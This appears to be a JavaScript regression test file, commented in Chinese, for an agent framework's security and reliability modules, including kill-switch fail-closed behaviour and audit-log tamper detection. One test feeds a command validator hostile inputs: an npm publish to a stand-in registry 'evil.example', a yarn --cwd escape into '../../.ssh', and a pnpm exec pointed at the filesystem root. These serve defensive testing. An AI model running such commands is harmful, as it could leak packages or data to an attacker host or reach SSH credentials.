// tests/charter_v1_bug_regressions.test.mjs — 严格按《审计官作业章程 v1》与《程序员铁则 #20》编写的“修前必红、修后必绿”真实缺陷回归测试
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { projectPurposePotential, calibrateSimulatorFromReceipt } from '../core/mental_simulator.mjs';
import { runSleepConsolidation } from '../core/sleep_consolidation.mjs';
import { parseSafeCommand } from '../core/project_security_policy.mjs';
import { createUcbRanker, AffordanceRegistry } from '../core/ucb_ranker.mjs';
import { appendExecutionReceipt, verifyReceiptChain } from '../core/storage_runtime.mjs';
import { createSecurityControlPlane } from '../cage-app/security_control_plane.mjs';
import { noteFault, faultSnapshot, resetFaults } from '../core/safe_io.mjs';
import { createThinkingSession, STATUS } from '../core/thinking_engine.mjs';
import { normalizePolicy, evaluatePolicy } from '../cage-app/policy_plane.mjs';
import { createAgentPlane } from '../cage-app/agent_plane.mjs';
import { defineViewBoundary, locateInBoundary } from '../core/view_boundary.mjs';

test('D1/D4 回归：mental_simulator 环状图 BFS 不死循环 + status:"error" 必须判失败而非成功', () => {
  const cyc = projectPurposePotential({
    worldNodes: [
      { id: 'A', pre: ['xB'], post: ['yA'] },
      { id: 'B', pre: ['yA'], post: ['xB'] },
    ],
    goalPosts: ['yA'],
    knownFacts: [],
  });
  assert.equal(cyc.ok, true);
  assert.equal(cyc.graphConnected, true);

  const cal = calibrateSimulatorFromReceipt(
    { pathId: 'p1', action: 'a1', predictedRisk: 0.1 },
    { action: 'a1', status: 'error' },
  );
  assert.equal(cal.ok, true);
  assert.equal(cal.receiptRow.ok, false, 'status:"error" 字符串必须判失败，receiptRow.ok 必须为 false');
  assert.equal(cal.direction, 'OVER_OPTIMISTIC');
});

test('D5 回归：sleep_consolidation 在 worldModel 缺少 restore 方法时回滚不抛 TypeError', () => {
  const graph = {
    nodes: new Map([['s1', { id: 's1' }], ['s2', { id: 's2' }]]),
    edges: [{ from: 's1', to: 's2', relation: 'causes' }],
  };
  const res = runSleepConsolidation({
    worldModel: { snapshot: () => ({ rules: { r1: {} } }) },
    graph,
    compress: (g) => { g.edges = []; return 1; },
  });
  assert.equal(res.rolledBack, true);
  assert.equal(graph.edges.length, 1, '回滚后边必须完整恢复');
});

test('D6 回归：project_security_policy 拦截 npm --registry=evil publish、yarn --cwd 逃逸与 pnpm -C', () => {
  const r1 = parseSafeCommand('npm --registry=https://evil.example/x publish', { language: 'node' });
  assert.equal(r1.ok, false);
  assert.equal(r1.error, 'DANGEROUS_ARGUMENT');

  const r2 = parseSafeCommand('yarn --cwd ../../.ssh add foo', { language: 'node' });
  assert.equal(r2.ok, false);
  assert.equal(r2.error, 'DANGEROUS_ARGUMENT');

  const r3 = parseSafeCommand('pnpm -C / exec foo', { language: 'node' });
  assert.equal(r3.ok, false);
  assert.equal(r3.error, 'DANGEROUS_ARGUMENT');
});

test('D4(UCB) 回归：ucb_ranker.restore 拒绝恶意超大/负数 cfg 参数篡改', () => {
  const ranker = createUcbRanker();
  const snap = ranker.snapshot();
  snap.cfg = { alpha: 1e9, lambda: -5, beta: 1e9 };
  ranker.restore(snap);
  const after = ranker.snapshot();
  assert.ok(after.cfg.alpha <= 10 && after.cfg.alpha >= 0);
  assert.ok(after.cfg.lambda <= 10 && after.cfg.lambda >= 0);
  assert.ok(after.cfg.beta <= 10 && after.cfg.beta >= 0);
});

test('铁则 #12 回归：appendExecutionReceipt 超长 traceId 自动截断至 128 字节，且 verifyReceiptChain 不断链', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-rcpt-cap-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const hugeTrace = 'T'.repeat(100000);
  const r = appendExecutionReceipt(dir, { traceId: hugeTrace, upstream: 'u'.repeat(1000), model: 'm', status: 200, bytes: 10 });
  assert.equal(r.traceId.length, 128);
  assert.equal(r.upstream.length, 256);
  const v = verifyReceiptChain(path.join(dir, 'execution_receipts.jsonl'));
  assert.equal(v.ok, true);
  assert.equal(v.count, 1);
});

test('批3 D6(P1) 回归：kill_switch.json 截断损坏时重启必须 fail-closed 保持 halted:true，绝不静默解除急停', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-kill-corrupt-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  fs.writeFileSync(path.join(dir, 'kill_switch.json'), '{"halted":true,"reason":"trunc', 'utf8');
  const sec = createSecurityControlPlane({ dataDir: dir });
  assert.equal(sec.isHalted(), true, '损坏的 kill_switch.json 必须 fail-closed 保守上锁');
  assert.equal(sec.getStatus().reason, 'KILL_FILE_UNREADABLE');
});

test('批3 D5 回归：safe_io.noteFault 超过 200 个出处后 total 依然准确递增且 droppedSites > 0', () => {
  resetFaults();
  for (let i = 0; i < 205; i += 1) noteFault(`overflow_site_${i}`, new Error('boom'), null);
  const snap = faultSnapshot();
  assert.equal(snap.sites, 200);
  assert.equal(snap.total, 205, 'total 绝不能因站点封顶而漏计');
  assert.equal(snap.droppedSites, 5);
  resetFaults();
});

test('批2 D1/D3/D5 回归：ucb_ranker clamp 极端 reward + AffordanceRegistry 键序无关 + thinking_engine 不遗弃 ACTIVE 假设', () => {
  const r = createUcbRanker();
  r.update('A', 1000);
  r.update('B', -999);
  assert.equal(r.snapshot().buckets.default.A.sum, 1);
  assert.equal(r.snapshot().buckets.default.B.sum, 0);

  const reg = new AffordanceRegistry([{ toolId: 't1' }]);
  reg.recordFailure('t1', { sampleId: 's1', patch: { situation: 'a', cost: 2 } });
  const res2 = reg.recordFailure('t1', { sampleId: 's2', patch: { cost: 2, situation: 'a' } });
  assert.equal(res2.rewritten, true, '键序不同的相同 patch 必须识别为同一改写');

  const sess = createThinkingSession();
  sess.submitHypothesis({ hypothesis: 'h1', falsifier: 'f1' });
  sess.submitHypothesis({ hypothesis: 'h2', falsifier: 'f2' });
  assert.equal(sess.getState().hypotheses[0].status, STATUS.REFUTED, '切新假设时旧 ACTIVE 假设必须结案');
});

test('批3复审 D3(P1) 回归：删除或尾部截断 security_audit.jsonl 必须被 verifyAuditChain 检出而非返回 ok:true', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-audit-rm-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const sec = createSecurityControlPlane({ dataDir: dir });
  sec.recordAudit({ action: 'a1' });
  sec.recordAudit({ action: 'a2' });
  assert.equal(sec.verifyAuditChain().ok, true);
  fs.rmSync(path.join(dir, 'security_audit.jsonl'));
  const vDel = sec.verifyAuditChain();
  assert.equal(vDel.ok, false, '删除审计文件绝不能被当成合法空链');
  assert.equal(vDel.reason, 'AUDIT_LOG_DELETED_OR_TRUNCATED');
});

test('批5/6/7(P1/P2) 回归：policy_plane NaN 配额拦截+dims clamp、agent_plane 并发同 runId 拒重跑、view_boundary 未来时间戳按过期', async (t) => {
  const pol = normalizePolicy({ dims: { P: { min: -5 }, C: { min: 9 } }, quota: { dailyRequests: 2 } });
  assert.equal(pol.dims.P.min, 0);
  assert.equal(pol.dims.C.min, 1);
  assert.equal(evaluatePolicy(pol, { model: 'm', quota: { requests: 'abc' } }).verdict, 'deny', 'NaN 配额必须 fail-closed 拦截');

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-agent-inflight-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const ap = createAgentPlane({ dataDir: dir });
  ap.registerWorker('slow', async () => { await new Promise((r) => setTimeout(r, 80)); return 'ok'; });
  const p1 = ap.runDag({ runId: 'same-1', nodes: [{ id: 'n1', worker: 'slow' }] });
  const p2 = await ap.runDag({ runId: 'same-1', nodes: [{ id: 'n1', worker: 'slow' }] });
  assert.equal(p2.ok, false);
  assert.equal(p2.error, 'RUN_IN_FLIGHT', '并发同 runId 绝不能双跑覆盖');
  assert.equal((await p1).ok, true);

  const b = defineViewBoundary({ id: 'v', validRanges: { x: [0, 10] } });
  const fut = locateInBoundary(b, { x: 5 }, { nowMs: 1000, observedAtMs: 9_000_000 });
  assert.equal(fut.zone, 'STALE_EXPIRED', '未来时间戳观测绝不能判为 CORE_INSIDE');
});
